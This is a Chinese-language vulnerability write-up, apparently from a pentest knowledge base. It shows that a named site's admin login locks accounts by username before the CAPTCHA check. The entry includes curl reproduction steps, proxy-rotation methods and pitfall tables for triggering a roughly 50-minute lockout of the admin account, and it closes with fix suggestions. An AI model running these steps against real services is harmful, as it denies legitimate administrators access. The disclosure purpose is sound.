# 后台登录 username 维度账号锁定：判定在 Turnstile 之前，匿名可对任意账号施加约 50 分钟锁定

## 一句话
`POST /api/admin/login` 把「失败计数 / 锁定」记在 **username 维度**，且该判定发生在 **Turnstile 校验之前**：
匿名者不需要 token、不需要凭据，直接提交 `username=admin` 即可命中 `429 TOO_MANY_REQUESTS` + `Retry-After ≈ 3116s`（约 52 分钟），
且**换出口 IP 无效**（8 个干净出口全部命中同一锁定）。

## 影响与边界
- **可用性面（本条主结论）**：任意匿名者对一个已知管理员标识发 1 发即可续期锁定，真实管理员在锁定期内无法登录后台 ⇒ 低成本的定向 DoS。
- **不是鉴权绕过 / 不是数据读取**：本轮零会话、零后台数据、零口令正确判读；管理员侧只是"登不进去"。
- **未做持续压制**：只观测到单次锁定的建立与时长，未做长时间反复续期（超出授权边界）。
- **同时是一个判据陷阱**：因为锁在 Turnstile 之前，后续所有弱凭据测试都会返回 429，容易被误读成"凭据被拒"。

## 前置条件
1. 目标登录端点为零鉴权可达的 JSON API（`POST /api/admin/login`）。
2. 验证机需有**多个可切换的真实出口 IP**（代理池按节点 pin；`curl --noproxy '*'` 或显式代理绑定；平台 mitm 代理会统一出口，直接毁掉 IP 维度判据）。
3. 必须有**同节点、同一时间窗的对照账号**（本例用 `administrator` 与随机不存在用户名）—— 这是排除"该 IP 被整站封"的唯一手段。
4. 串行 ≥2s；不并发；不做字典；单账号总发次 ≤5。
5. 关闭自动换 IP（`auto_off` / pin 节点）：判据要求"同一出口"内做多变量对照。

## 复现步骤

### Step 0：变量与 body 契约
```bash
API=https://api.ailighthousehub.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
J='Content-Type: application/json'
# body 最小集即可触发锁定判定（不需要 turnstileToken）
# {"username":"admin","password":"zzNotReal!9"}
```

### Step 1：决定性三向对照（同一节点、同一秒、零 token）
```bash
# 1a) 真实管理员标识
curl -sS -k --noproxy '*' -A "$UA" -H "$J" -D a.h \
  -d '{"username":"admin","password":"zzNotReal!9"}' "$API/api/admin/login" \
  -w '\n[%{http_code} %{size_download}]\n'
# 实测 GW-19（出口 186.55.15.178，全新鲜节点，首发）→ 429 / 82字(112B)
#   {"success":false,"error":{"code":"TOO_MANY_REQUESTS","message":"登录尝试过于频繁，请稍后再试。"}}
#   Retry-After: 3116

# 1b) 同节点同秒：相邻但不同的账号
curl -sS -k --noproxy '*' -A "$UA" -H "$J" \
  -d '{"username":"administrator","password":"zzNotReal!9"}' "$API/api/admin/login" \
  -w '\n[%{http_code} %{size_download}]\n'
# 实测 → 400 / 78字(102B) {"success":false,"error":{"code":"TURNSTILE_FAILED","message":"人机验证未通过，请重试。"}}

# 1c) 同节点同秒：两个随机不存在用户名
curl ... -d '{"username":"zzNoSuchUser9x8q","password":"zzNotReal!9"}' ...   # → 400/102B TURNSTILE_FAILED
curl ... -d '{"username":"zz-1794459917-nouser","password":"zzNotReal!9"}' ... # → 400/102B TURNSTILE_FAILED
```
**判据（这条是全条的核心）**：同一出口、同一秒内，`admin` 得 429 而 `administrator`/随机名得 400 TURNSTILE_FAILED
⇒ 该 429 **既不是 IP 桶、也不是全局限流**，只能来自 **username 维度的账号锁定**；
同时 400 落在 TURNSTILE_FAILED（而非 UNAUTHORIZED），说明**锁定判定在 Turnstile 之前**——匿名者连人机验证都不用过就能触发。

### Step 2：两层限速的分离（IP 桶 vs username 锁）
```bash
# 用同一个"从未出现过的"用户名在多个全新节点各发 1 次（每节点首发）
for n in GW-25 GW-26 GW-27 GW-30 GW-31 GW-32; do
  pin $n; curl ... -d '{"username":"zzlktest-<ts>","password":"zzNotReal!9"}' ...
done
# 实测：6 个节点全部 400/78字(102B) TURNSTILE_FAILED，零 429
```
阈值观察（同一节点连发）：前 5 发 `400/102B TURNSTILE_FAILED`，第 6 发转 `429`、`Retry-After: 895`（≈15 分钟）—— **这是出口 IP 桶**。
紧接着在该 IP 桶已满的节点上，用 `admin` + 真 token 投 1 发 → `429 / Retry-After: 2984`（≈50 分钟）。
**判据：两层桶的 `Retry-After` 量级不同（IP 桶 ≈895–897s / 15min；username 锁 ≈2984–3116s / 50min），以此区分。**
⚠ 两者**响应体完全相同**（同为 `TOO_MANY_REQUESTS` 82 字 / 112B），**不能**靠 body 字节数分辨，必须靠 Retry-After + 发次位置 + 对照账号。

### Step 3：token 无关性与跨出口无效
```bash
# 3a) 同一个已锁账号：不带 token 与带假 token，响应同构
curl ... -d '{"username":"admin","password":"zzNotReal!9"}' ...
curl ... -d '{"username":"admin","password":"zzNotReal!9","totpCode":"","turnstileToken":"XXXX.DUMMY.TOKEN.XXXX","deviceToken":"","trustDeviceDays":0}' ...
# 实测：均 429，Retry-After 3138 / 0（逐字节相同）⇒ 锁定在 token 校验之前，token 有无不影响

# 3b) 换出口重打 admin（8 个不同出口）
# 实测：全部 429（RA 3116 / 2984 / 3388 / 3395 / 3402 / 3536 / 3595 …）⇒ username 锁跨 IP 共享
```
**判据：username 锁的键是归一化后的精确账号标识（`admin` 命中而 `administrator` 不命中），跨源地址共享；IP 轮换对它完全无效。**

## 判据汇总表
| 观察 | 归因 | 处置 |
|---|---|---|
| 全新出口首发 `admin` → `429` + RA≈3000–3200s | **username 账号锁** | 该账号在锁定期内不可测；换账号做基线 |
| 同节点同秒 `administrator`/随机名 → `400 TURNSTILE_FAILED` (102B) | 走到人机校验，说明本节点 IP 桶为空 | 这就是"干净基线" |
| 同节点第 6 发 → `429` + RA≈895–900s | **出口 IP 桶**（5 次/15 分钟） | 等待或换干净节点 |
| `401 UNAUTHORIZED` (71字/89B)「用户名或密码错误。」 | 口令校验分支 | 唯一有效的凭据判读信号 |
| 带/不带 token 的 429 逐字节相同 | 锁定判定在 Turnstile 之前 | 不要幻想"过验证码就能解锁" |

## 常见失败原因（踩坑表）
| 现象 | 原因 / 处置 |
|---|---|
| 把 `429` 当成"口令被拒绝 / 弱口令不成立" | 锁在口令校验之前；先确认该 username 是否已被锁（用同节点 `administrator` 做对照） |
| 用 `admin` 反复试口令 | 每发都在续期锁定，永远到不了口令分支，且把唯一目标账号锁死（≈50min） |
| 首次即 429 就断言"username 锁" | 该代理节点可能被前序任务用过（IP 桶已满）。必须换一个**从未向目标发过包**的节点，并在同节点同秒做 `administrator` 对照 |
| 想用 `X-Forwarded-For` / `X-Real-IP` 绕过 | 已证不采信；桶键是真实 TCP 源 IP（IP 桶）或 username（账号锁） |
| 走平台 mitm 代理 | 出口被统一，跨出口结论必然失真；该域常见 TLS EOF（表现为全 000） |
| 把 102B 与 112B 当成两种账号锁 | 102B 是 `TURNSTILE_FAILED`、112B 是 `TOO_MANY_REQUESTS`；两种 429（IP 桶 / 账号锁）body 完全一样，只能看 RA |
| 换账号后仍 429 | 换的仍是同一 IP 桶；换节点再试，且注意新节点也可能脏 |

## 修复建议
1. 把账号锁定/失败计数移到 **Turnstile 校验之后**，或对同一 username 的锁定请求也强制要求先过人机验证；
2. 账号锁定改**指数退避 + 短窗口**（如 30s→2min→5min 上限），或改用"延迟响应 + 告警"而非硬锁，避免被当 DoS 武器；
3. 引入"验证码/邮件自助解锁"路径，防止第三方恶意锁死管理员；
4. IP 桶与账号桶的响应状态码/文案/长度应统一，避免桶类型被外部区分（当前仅靠 Retry-After 可区分，属于附带情报）。

## 关联条目
- kb#27969：同站 `/api/admin/login-config` 零鉴权披露（证明登录链路为口令+Turnstile+TOTP）。
- kb#27897：同平台登录限流按出口 IP 记账（IP 桶机制）。
- kb#28149：同平台 agent/promoter 弱凭据证伪（5 次/15 分钟出口 IP 桶）。
- kb#27447（lyxazy.top 双桶）、kb#27738（shopify 后台 423）、kb#1388（buycard 账号锁）、kb#27956（lkami.cn 三态）—— 同主题不同产品，判据可对照。